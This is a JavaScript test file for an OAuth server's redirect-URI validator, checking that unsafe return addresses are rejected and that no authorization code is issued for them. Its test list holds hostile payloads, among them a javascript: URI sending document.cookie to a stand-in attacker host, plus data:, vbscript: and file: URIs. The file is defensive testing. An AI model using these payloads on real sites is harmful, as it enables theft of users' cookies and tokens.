import test from "node:test";
import assert from "node:assert/strict";

process.env.JWT_ACCESS_SECRET = process.env.JWT_ACCESS_SECRET || "test-secret-0123456789abcdef0123456789ab";
process.env.JWT_REFRESH_SECRET = process.env.JWT_REFRESH_SECRET || "test-refresh-secret-0123456789abcdef";
process.env.DATABASE_URL = process.env.DATABASE_URL || "postgres://localhost:5432/test";

const { isSafeRedirectUri } = await import("../src/lib/oauth-redirect.js");
const { issueAuthorizationCode } = await import("../src/routes/oauth.routes.js");

// A javascript: return address ran attacker code on the approval page (window.location.assign) with the signed-in
// person's tokens. Only web addresses may be used.
const ATTACKS = [
  "javascript:fetch('//evil.example/?'+document.cookie)//",
  "JavaScript:alert(1)",
  "data:text/html,<script>alert(1)</script>",
  "vbscript:msgbox(1)",
  "file:///C:/Windows/win.ini",
  "nexusforge://callback",
  "http://evil.example/callback",
  "https://user:pass@app.example.com/cb",
  "https://app.example.com/cb#fragment",
  "not a url",
];

test("only https (or http on this computer) return addresses are accepted", () => {
  for (const ok of ["https://app.example.com/oauth/callback", "https://app.example.com/cb?x=1", "http://localhost:3000/cb", "http://127.0.0.1:8080/cb", "http://[::1]:5000/cb"]) {
    assert.equal(isSafeRedirectUri(ok), true, ok);
  }
  for (const bad of ATTACKS) assert.equal(isSafeRedirectUri(bad), false, bad);
  assert.equal(isSafeRedirectUri(undefined), false);
  assert.equal(isSafeRedirectUri(`https://a.example/${"x".repeat(3000)}`), false);
});

test("an unsafe address stored before the rule existed is refused at approval time", async () => {
  for (const redirectUri of ATTACKS.slice(0, 3)) {
    let created = false;
    const result = await issueAuthorizationCode({
      response_type: "code",
      client_id: "old-client",
      redirect_uri: redirectUri,
      db: {
        oAuthClient: { findUnique: async () => ({ clientId: "old-client", enabled: true, redirectUris: [redirectUri] }) },
        oAuthAuthorizationCode: {
          create: async ({ data }) => {
            created = true;
            return data;
          },
        },
      },
      user: { id: "user-1" },
    });
    assert.equal(result.status, 400, redirectUri);
    assert.equal(created, false, "no authorization code may be issued");
  }
});
